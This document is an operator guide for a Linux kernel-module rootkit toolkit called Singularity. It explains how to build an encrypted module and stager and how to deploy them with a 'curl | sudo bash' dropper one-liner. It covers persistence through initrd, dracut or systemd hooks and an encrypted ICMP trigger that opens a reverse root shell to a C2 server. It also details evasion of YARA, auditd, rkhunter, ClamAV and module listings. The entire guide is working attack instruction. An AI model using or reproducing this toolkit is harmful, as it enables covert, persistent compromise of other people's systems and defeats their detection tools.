# OPERATOR GUIDE — Singularity Toolkit

Production-ready LKM rootkit toolkit: build once, deploy to any target.

## Overview

```
┌──────────────┐    ┌──────────────┐    ┌──────────────┐
│  Your machine │    │    Target     │    │   C2 Server   │
│              │    │              │    │              │
│  make release │───▶│  install.sh   │    │  c2_session.py    │
│  (build .ko,  │    │  (deploy      │    │  <C2_PORT>    │
│   blob, stager,│   │   stager+blob │    │              │
│   loader)     │    │   + cron)     │    │              │
└──────────────┘    └──────┬───────┘    └──────▲───────┘
                           │                     │
                    ICMP seq=random ──────────────┘
                    + payload "SINGTRIG"
                    → PTY root shell
```

## Prerequisites

**Build machine:**
- Linux (any distro)
- GCC
- Kernel headers for the target kernel (see Cross-Kernel Build)

**Target:**
- Linux kernel 3.10–6.12 (CentOS 7 through Ubuntu 24.04; see Cross-Kernel Compatibility table)
- Root access
- `modules_disabled = 0` (`cat /proc/sys/kernel/modules_disabled`)
- No secure boot (or module signing disabled)

**C2 server:**
- Any host reachable from target
- `python3 dist/c2_session.py --listen <C2_PORT>` (framed peer; a plain `nc` cannot complete the handshake)

## Configuration

Edit `config.mk` before building:

```makefile
C2_IP = 10.0.0.1          # C2 server IP (where reverse shell connects)
C2_PORT = 443              # C2 port (443 blends with HTTPS)
MODULE_NAME = net_core_helper  # Module name (must NOT contain "singularity")
# The deployed names are fixed by persist/install.sh
# (/var/lib/.cache_helper, /var/lib/.cache_sysdata); they are hidden by the
# .cache_ pattern and are not configurable build knobs.
```

**Critical rules:**
- `C2_IP` must be the C2 server's IP, not the target's
- `C2_PORT` must match your listener port
- `MODULE_NAME` must not contain identifiable strings
- The loader is embedded in the module (`loader_blob.h`) and never staged on disk

## Build

### Same-kernel build (target kernel = build machine kernel)

```bash
make release
```

Produces in `dist/`:
| File | Purpose |
|---|---|
| `blob.bin` | chacha20-encrypted .ko (YARA-proof) |
| `stager` | Generic blob loader (zero fingerprint) |
| `loader` | Revshell PTY agent (connects C2 on trigger) |
| `chacha_tool` | Encrypt/decrypt utility (for debugging) |
| `c2_session.py` | Framed relay peer (required for the reverse shell) |

### Cross-kernel build (target kernel ≠ build machine kernel)

**Option A: Target kernel headers installed on build machine**

```bash
# Install headers for target kernel (Debian/Ubuntu example)
apt install linux-headers-6.8.0-147-generic

# Build for that kernel
make release TARGET_KVER=6.8.0-147-generic
```

**Option B: Headers from target machine**

```bash
# On target: copy headers
tar czf /tmp/headers.tar.gz /lib/modules/$(uname -r)/build /usr/src/linux-headers-$(uname -r)

# On build machine:
mkdir -p /opt/target-headers
tar xzf headers.tar.gz -C /opt/target-headers
make release TARGET_KVER=6.8.0-147-generic KDIR=/opt/target-headers/lib/modules/6.8.0-147-generic/build
```

**Option C: Build on the target itself (simplest)**

```bash
# Copy source to target, build there
scp -r singularity/ target:/tmp/
ssh target "cd /tmp/singularity && make release"
```

### Compile service + GitHub Actions gate

`server/compile_service.py` builds for the client kernel, packages the exact
candidate (`module.ko`, `dist/`, `config.mk`) and dispatches
`.github/workflows/kernel-gate.yml`. The workflow runs the full suite on the
exact kernel and posts `result.json` back. Until every check passes, `/ko/<job>`
is not released; failures return `error.code`, `error.check` (index/id/name/
detail), and the ordered `checks` list.

Required environment on the compile-service host:

```bash
CS_TOKEN=<client X-Token>
CS_CI_TOKEN=<GitHub workflow X-CS-Token>
GH_REPO=tabitob/Singularity
GH_TOKEN=<fine-grained token: actions:write/read, contents:read>
GH_WORKFLOW=kernel-gate.yml
CS_CI_SUITE=all
CS_CI_TIMEOUT=7200
# optional: public base URL passed as workflow_dispatch input (fallback vars.CS_URL)
CS_PUBLIC_URL=https://compile-service.example:8099
# local-only builds without the gate (not production):
# CS_CI_REQUIRED=0
```

GitHub repo configuration:
- variable `CS_URL` = public base URL of `compile_service.py`
- secret `CS_CI_TOKEN` = same value as `CS_CI_TOKEN` on the service

Workflow dispatch is fail-closed: missing GitHub credentials, workflow
failure, timeout, malformed callback, wrong kernel or module SHA-256, or an
empty check list all fail the job and never return a module. Custom kernels
are registered in the service registry (`/kernels`); the next rootkit push
matrix includes `ci/cells-hosted.txt` (8 base cells) plus those custom cells.
Kernel distro packages are provisioned automatically; custom-built kernels
must supply an uploaded boot bundle (`vmlinuz`, `initrd`, `headers.tar.gz`).

### Client one-liner

Start the dropper server with `TOKEN` and `CS_URL` (and optional `CS_TOKEN`
if it differs from `TOKEN`, plus `PUBLIC_URL` behind a TLS proxy):

```bash
TOKEN=<token-client> CS_URL=http://<compile-service>:8099 \
CS_TOKEN=<compile-service-token> PUBLIC_URL=https://<dropper>:8443 \
python3 server/dropper_server.py
```

The target needs one command as root — no files, headers, or env vars:

```bash
curl -sk https://<dropper>:8443/drop.sh/<token-client> | sudo bash
```

The server validates the URL token, injects `C2`, `TOKEN`, `CS_TOKEN`, and
`CS_URL` into the script, then the client runs `/hello` → compile service →
GitHub Actions gate → fileless memory load. The URL token is a secret; use
HTTPS and rotate it if leaked. The injected assignments deliberately override
any client environment for `C2`/`TOKEN`/`CS_TOKEN`/`CS_URL` so a client env
cannot redirect the bootstrap token to another host; the one-liner needs no
client env.

## Deploy (kernel-level persistence)

```bash
# Copy release artifacts to target
scp -r singularity/ target:/tmp/

# On target (as root):
cd /tmp/singularity
sudo bash persist/install.sh dist
```

This deploys the module blob + stager using one of three persistence paths,
selected automatically by `install.sh` based on the running kernel/distro:

### Path A — initramfs-tools (Ubuntu/Debian, kernel ≥ 5.x)

Module blob + stager are injected into the initrd via a `local-bottom` hook.
The module loads on every boot **before** `switch_root`, with zero userspace
persistence (no cron, no systemd unit, no daemon).  The repacked initrd is
sanity-checked (zstream valid, blob present) before the original is replaced.

While armed, the live initrd is write/rename-protected: a plain root
`update-initramfs -u` fails at the final replace (`ENOENT`, a `.new` may be
left behind) and the boot image is not touched (fail-closed). To regenerate
on purpose, run it inside the unlock window:

```bash
sudo -E TRIGGER_SECRET=... python3 scripts/unlock.py --write
sudo update-initramfs -u -k "$(uname -r)"
sudo -E TRIGGER_SECRET=... python3 scripts/unlock.py --remove
```

The post-update hook (`/etc/initramfs/post-update.d/zz-netcore`) re-injects
the payload into the regenerated image; reboot afterwards — the running
module keeps its boot-time baseline, so initrd stat camouflage only matches
the new image after the reboot.

### Path B — dracut (CentOS 7, kernel 3.10)

A pre-pivot hook script is injected at `usr/lib/dracut/hooks/pre-pivot/`
(it runs the stager in a subshell, not `exec`, so dracut's pre-pivot cleanup
still runs). Dracut does not auto-rebuild; the `/etc/kernel/install.d/`
hook re-injects on kernel upgrades.

### Path C — systemd service (Ubuntu 16.04, kernel 4.4)

On kernel 4.4 targets, dracut and initramfs-tools paths are unavailable or
unreliable.  `install.sh` falls back to a systemd service unit:

- Unit name: `kmod-net-mgr.service`
- `After=sshd.service` (loads after SSH is up)
- Executes the stager + blob directly at boot from the staged paths

This is the **only persistence path that uses a systemd unit**.  All other
kernels/distros use an initrd-level mechanism with no systemd involvement.

**After any persistence path:**

The loader is embedded in the module and written to a tmpfs memfd at
trigger time. The blob and stager are staged under /var/lib/ during install
and injected into the initrd; the staged copies remain there (see the
Disk-artifacts row) until removed.

Module loads immediately via stager, and on every boot via the selected
persistence path.


## Trigger Reverse Shell

```bash
# On C2 server (framed relay peer — nc cannot complete the handshake):
export TRIGGER_SECRET=<32-char secret from config.mk>
python3 dist/c2_session.py --listen "$(awk '$1=="C2_PORT"{print $3}' config.mk)"

# From the C2 host (the trigger only fires when the source IP equals C2_IP;
sudo -E TRIGGER_SECRET=<32-char secret from config.mk> python3 scripts/trigger.py <target_ip>
```

The source check compares `iph->saddr` against the **build-time** `C2_IP`; a
trigger sent from any other address is ignored. Run it on the C2 host (or
with that address as the source).

The trigger sends ICMP echo with:
- ICMP ID: derived from `TRIGGER_SECRET` (`NCH_ICMP_ID`) and rotated
  hourly; the sequence number is random per probe.
- The ICMP ID is derived from the secret, never sent as a fixed constant.
- Payload: **chacha20-encrypted** — `[8B timestamp][12B nonce][12B ct][24B pad]`
  (56 bytes total), where the ciphertext decrypts to the build's
  `ICMP_MAGIC_PAYLOAD` magic (config.mk) + the timestamp. Requires the same
  `TRIGGER_SECRET` as the module build. The window is one-sided: the module
  accepts `ts <= now && now - ts <= 30`, so the sender's clock must not lag
  the target (send from a clock-synced machine). No plaintext signature on
  the wire.
- Sessions: the target connects back and speaks a TLS-record-shaped prefix
  (`16 03 01 ...`) followed by a nonce handshake; every frame is
  ChaCha20-encrypted with a 16-byte HMAC-SHA256 tag, and both sides exchange
  key-confirmation frames first. A wrong secret aborts the handshake, so
  the operator needs `dist/c2_session.py` (not `nc`) as the peer.

The target's kernel module intercepts this and spawns a PTY root shell that connects back to `C2_IP:C2_PORT`.

**Verify shell:**
```bash
# In the relay session (stdin is forwarded to the target PTY):
id -u        # should print 0
hostname     # target hostname
```

## Verify Deployment

Run on target:

```bash
make test
```

Tests:
1. Pattern hiding active (module armed)
2. No kernel oops
3. No auditd finit_module events
4. ICMP trigger → PTY root shell (id -u = 0)
5. No plaintext .ko on disk
6. Persistence footprint: no cron lines, loader staged, persistence hook present

Exit 0 = all pass.  For the full battery suite see **Battery Tests** below.




## Uninstall

```bash
sudo -E TRIGGER_SECRET=<32-byte secret> bash persist/uninstall.sh
sudo reboot
```

The uninstall verifies the unlock token derived from `TRIGGER_SECRET` before
touching anything and fails closed without it; it strips every boot image and
refuses to report success while any staged artifact remains.

This removes the persistence hook (initrd repack / dracut module / systemd
unit, depending on the path that was installed), stages a clean initrd, and
removes the loader.  After reboot the module is gone and the boot chain is
clean.


`update-initramfs` on a loaded target is denied by the module's write/rename
protection (see Persistence); older builds could hang, so the supported path
is the unlock-window sequence above, followed by a reboot.

## Stealth Properties

| Property | Status |
|---|---|
| YARA scan (blob) | 0/4 Elastic rules match (chacha20 encrypted) |
| YARA scan (stager) | 0 rootkit strings |
| lsmod / /proc/modules | Module hidden (self-hide) |
| /proc/kallsyms | Symbols zeroed |
| enabled_functions (ftrace) | tramp: lines filtered |
| auditd module load | Suppressed (netlink filter) |
| ksentinel (ftrace integrity monitor) | 0 violations — coexists in both load orders |
| chkrootkit / rkhunter / ClamAV | clean while armed (generic warnings only) |
| Port fingerprint | Hidden C2 port (default 8443); the module blocks new binds on it |
| ICMP auth | chacha20-encrypted payload + one-sided 30s timestamp window (anti-replay) |
| C2 traffic | TLS-record-shaped prefix; flow classifies as TLS |
| Loader at rest | Embedded in the module; exec'd from tmpfs (RAM) and unlinked — no loader file on the rootfs |
| Persistence at rest | initrd-embedded (kernel-level, Path A/B); systemd unit (Path C, 4.4 only); **no plaintext .ko, no cron, no daemon** |
| Disk artifacts (honest) | **Seven artifact classes**, not zero: repacked initrd (payload inside), `/var/lib/.cache_sys/`, `/etc/initramfs/post-update.d/zz-netcore`, `/var/lib/.cache_hash`, `/var/lib/.cache_helper`, `/var/lib/.cache_sysdata`, and the dracut/systemd hooks where that path is used (`/etc/kernel/install.d/99-nch-persist.install`, `kmod-net-mgr.service`); the live initrd is unlink-protected. No initrd backup copy is kept. |
| Initrd camouflage | dentry/read camouflage (v6 F2) DISABLED (2 host crashes); the v9 stat/fstat spoof is active and verified (C15); the write-hook sha256 substitution is now asserted by C20 (39/39 log); size delta remains visible to FIM |
| mod_tree (v6, F3.1) | within_module → nch_self range check — VERIFIED stable; mod_tree entry removal active on >= 4.4 with CONFIG_MODULES_TREE_LOOKUP (C22 observer scan: our module absent, other modules resolve; 3.10 is list-only); Volatility `linux.hidden_modules` not yet run in CI |
| Bolt-on protections | `unlink`/`unlinkat`/`rename`/`renameat2` denied for pattern paths + live initrd (unlock: derived `/var/lib/.<sha256(secret+"ul")[:8]>` via scripts/unlock.py; the legacy fixed path was removed in v8.10); bind :8443 (v4+v6) → EADDRINUSE; `update-initramfs -u` runs only in the unlock window and the post-update hook re-injects, re-arming after the reboot |
| Known leak | blob+stager are plaintext inside the initrd cpio and the ChaCha key is embedded in the stager — offline decryption is trivial |

## Troubleshooting

**Module doesn't load at boot:**
- Check `cat /proc/sys/kernel/modules_disabled` (must be 0)
- Verify the blob is inside the initrd: `lsinitramfs /boot/initrd.img-$(uname -r) | grep system_cache`
- For dracut targets: `lsinitrd | grep system_cache`
- For systemd (4.4): `systemctl status kmod-net-mgr`
- Manually load: `dist/stager dist/blob.bin`

**ICMP trigger doesn't fire:**
- Trigger must be sent as root (raw socket) and from a clock-synced machine
- Verify `TRIGGER_SECRET` in config.mk matches the module build
- Verify the source IP equals the build-time `C2_IP` (run the trigger on the C2 host; a 127.0.0.1 build only fires from localhost)
- Check the stager/blob names (`/var/lib/.cache_helper`, `/var/lib/.cache_sysdata`; fixed by `persist/install.sh`) and that the initrd carries the loader


**Reverse shell doesn't connect:**
- Check C2 listener is running: `python3 dist/c2_session.py --listen 443`
- Check C2_IP in config.mk matches your listener
- Check C2_PORT matches
- Note: module blocks new binds on hidden port — use a different port for testing if needed

**Build fails:**
- Check kernel headers: `ls /lib/modules/$(uname -r)/build`
- For cross-kernel: ensure TARGET_KVER headers are installed
- Check GCC version matches kernel build compiler

**Kernel panic / boot hang:**
- Do NOT run `update-initramfs` or `depmod -A` on a loaded system
- If boot fails after install: pick the previous kernel in GRUB (Advanced
  options), then run `persist/uninstall.sh` from the working kernel and
  `update-initramfs -u` / `dracut -f` to restore a clean initrd.

## File Reference

```
singularity/
├── config.mk              # Per-target configuration (edit this)
├── Makefile               # Build system (make release / make test)
├── OPERATOR.md            # This guide
├── main.c                 # Module entry point
├── modules/               # Kernel module source (incl. icmp_chacha.c)
├── ftrace/                # ftrace hooking framework
├── include/               # Headers (trigger_secret.h generated at build)
├── loader/
│   ├── loader.c           # Revshell PTY agent (TLS-shaped prefix)
│   ├── chacha20.c         # Shared cipher
│   └── chacha_tool.c      # Encrypt/decrypt tool
├── persist/
│   ├── stager.c           # Blob loader (runs from initrd)
│   ├── initrd_hook        # initrd local-bottom script (kernel persistence)
│   ├── install.sh         # Deploy: initrd repack + loader
│   └── uninstall.sh       # Restore original initrd + cleanup
├── scripts/
│   └── trigger.py         # Encrypted ICMP trigger (chacha20)
├── test/
│   ├── e2e_test.sh        # E2E validation suite
│   └── matrix/
│       └── battery.sh     # 39-assertion battery suite (C1-C21, opt-in C19 uninstall set)
└── obfuscator/            # Symbol randomizer (optional)
```


## Cross-Kernel Compatibility

| Kernel | Distro | Hook Backend | Persistence Path | Battery |
|--------|--------|-------------|-----------------|---------|
| 3.10 | CentOS 7 | kprobe | dracut (Path B) | C1-C15 (C16/C17 n/a) |
| 4.4 | Ubuntu 16.04 | kprobe | systemd kmod-net-mgr (Path C) | C1-C15 (C16/C17 n/a) |
| 5.4 | Ubuntu 20.04 | ftrace | initramfs-tools (Path A) | C1-C17 (v8.9 log) |
| 6.1 | Debian 12 | ftrace | initramfs-tools (Path A) | C1-C17 (v8.8 log) |
| 6.8 | Ubuntu 24.04 | ftrace | initramfs-tools (Path A) | C1-C21 (v9.17: 32 armed / 43 uninstall) |
| 6.12 | (various) | ftrace | initramfs-tools (Path A) | unverified (no v9 log) |

The hook backend is selected automatically in `hook_helper.h`:
- **ftrace** (kernel ≥ 4.17): lower overhead, supports `ftrace_regs` calling convention.
- **kprobe** (kernel < 4.17): fallback; tested on 3.10 and 4.4.

The stager tries `init_module(ptr, len)` first (fixes kprobe registration on 4.4),
then falls back to `finit_module(memfd)` if that fails.  On kernels >=4.17 the
blob is the encrypted stage-1 seed (`dist/net_seed_helper.ko`): the seed's
init synchronously waits for its kthread to load stage-2 from anonymous shmem
via `init_module_from_file` (or `load_module` fallback), retries three times,
and fails the seed load if stage-2 does not come up.  The kthread suppresses
the stage-2 `module_load` tracepoint; stage-2 adopts/hides the seed (sysfs,
module list, kallsyms, BTF, mod_tree, dmesg/kmsg, remove uevent).  On <4.17 the
blob remains the direct stage-2 module (seed is not built).


## Battery Tests

```bash
cd /tmp/singularity
bash test/matrix/battery.sh
```

The per-run total varies by mode: **32** armed, **39** fresh-insmod, **43**
uninstall (plus the update-chain run). Checks C1–C21 against the loaded module:

| Check | What it verifies |
|-------|-----------------|
| C1 | Artifacts present (fresh dir, or module already armed from initrd) |
| C2 | Fresh `insmod` (skipped when the initrd module is already armed) |
| C3 | Module hidden from `/proc/modules` and `lsmod` |
| C4 | Module hidden from `/sys/module/` |
| C5 | `/proc/kallsyms` symbols zeroed |
| C6 | Hidden file absent from readdir, control file visible |
| C7 | `stat` ENOENT on hidden path, control stat OK |
| C8 | ICMP trigger → encrypted relay PTY, `id -u` = 0 |
| C9 | kill -59 no-privesc |
| C10 | 0 oops in dmesg |
| C11 | taint = 0 |
| C12 | tracefs readable |
| C13 | Hidden C2 port filtered from `/proc/net/tcp` and `ss`, control port visible |
| C14 | ftrace liveness, AFF plausible, `tracing_on` roundtrip |
| C15 | initrd `stat` camouflage (ino/size/ctime-ns/dev) + fstat agrees |
| C16 | `io_uring_setup` → ENOSYS while armed (n/a < 5.1) |
| C17 | Unlock token exposes artifacts, hidden again on removal |
| C18 | taint still 0 after late phases |
| C19 | Uninstall idempotency + initrd free of payload (opt-in) |
| C20 | `sha256sum` of the live initrd serves the pre-inject baseline digest |
| C21 | bare renameat/openat2-write/faccessat2 on hidden paths → ENOENT |
| C42 | PID-probe oracles (kill/pidfd/ptrace/sched/taskstats...), all-signal kill gate, descendant exemption |
| C43 | fsnotify drops events for hidden-pattern names, control visible (`>=5.9`) |
| C44 | `chdir` into a hidden dir → ENOENT, control dir succeeds |
| C45 | D-Bus `systemctl` service-name filter blanks the hidden service, control preserved (all kernels) |
| C46 | `statfs` `f_ffree` invariant across plain `O_CREAT` re-opens |
| C47 | `/proc/kcore` returned ELF before arm, denied while armed; `/proc/vmcore` denied-or-absent; hidden fixture invisible |
**C16 is n/a below 5.1** (io_uring absent); C17 requires the tkprobe/stat spoof
(>=4.17); C43 is n/a below 5.9. All checks pass on the 6.8 cell (see the current
`test/matrix/6.8/battery-v9.16-*.log` logs); persistence-loaded cells skip the
fresh-insmod check by design.

```


## Kernel 6.1 (Debian 12) — verified 2026-11-10

Toolkit v7 builds and runs on kernel 6.1.0-54-cloud-amd64 (full-feature, no OFF switches):

- `make release RELEASE_ALLOW_DEFAULT=1` → all 5 artifacts, rc=0
- insmod rc=0, self-hide at +5s (`/proc/modules` 0, taint 0, kallsyms clean)
- pattern hiding verified (ls/stat/ENOENT)
- **ICMP trigger → PTY root shell verified end-to-end** (`id -u` = 0, `PTY_OK`), 0 oops

### Unload policy (all kernels)
In-place `rmmod`/`delete_module` of the hidden module is **not supported by design**:
`free_module` unmaps the module text before any in-hook unload path can return, and every
mechanism (redirect `regs->ip`, tail-jmp, call-orig) crashed on 6.1. The supported removal
path is `persist/uninstall.sh` + reboot (v4 semantics, verified). A `delete_module` syscall
against the hidden name fails gracefully with ENOENT — no crash, module stays hidden.

### 6.1-specific fixes baked into v7
- ftrace helper: `installed` flag + `fh_install_hooks_optional()` (kernel-specific symbols like
  `ctnetlink_dump_table` may be absent; partial install is fine).
- `nch_set_ip()` version-aware IP write (6.1 ftrace_regs layout differs from pt_regs).
- reset_tainted kthread stays resident (kthread_stop safety).
- exit path mirrors init guards (no unregister of never-registered ops).
- selfdefense `hook_find_module` masks the module name only while hidden.
- ICMP spawn: UMH argv/envp in static storage; no unlink race; no double-putname.
- version guards use raw `LINUX_VERSION_CODE` numbers (396288 = 6.12, 393728 = 6.4, 394240 = 6.6).


## Privilege Escalation

The `kill -59` privilege escalation path (`become_root`) has been **removed** in v8.9.
Use the ICMP → in-memory loader route as the sole privilege escalation and access mechanism.
This eliminates the detection oracle (uid flip + process tree vanish) that `kill -59` created.
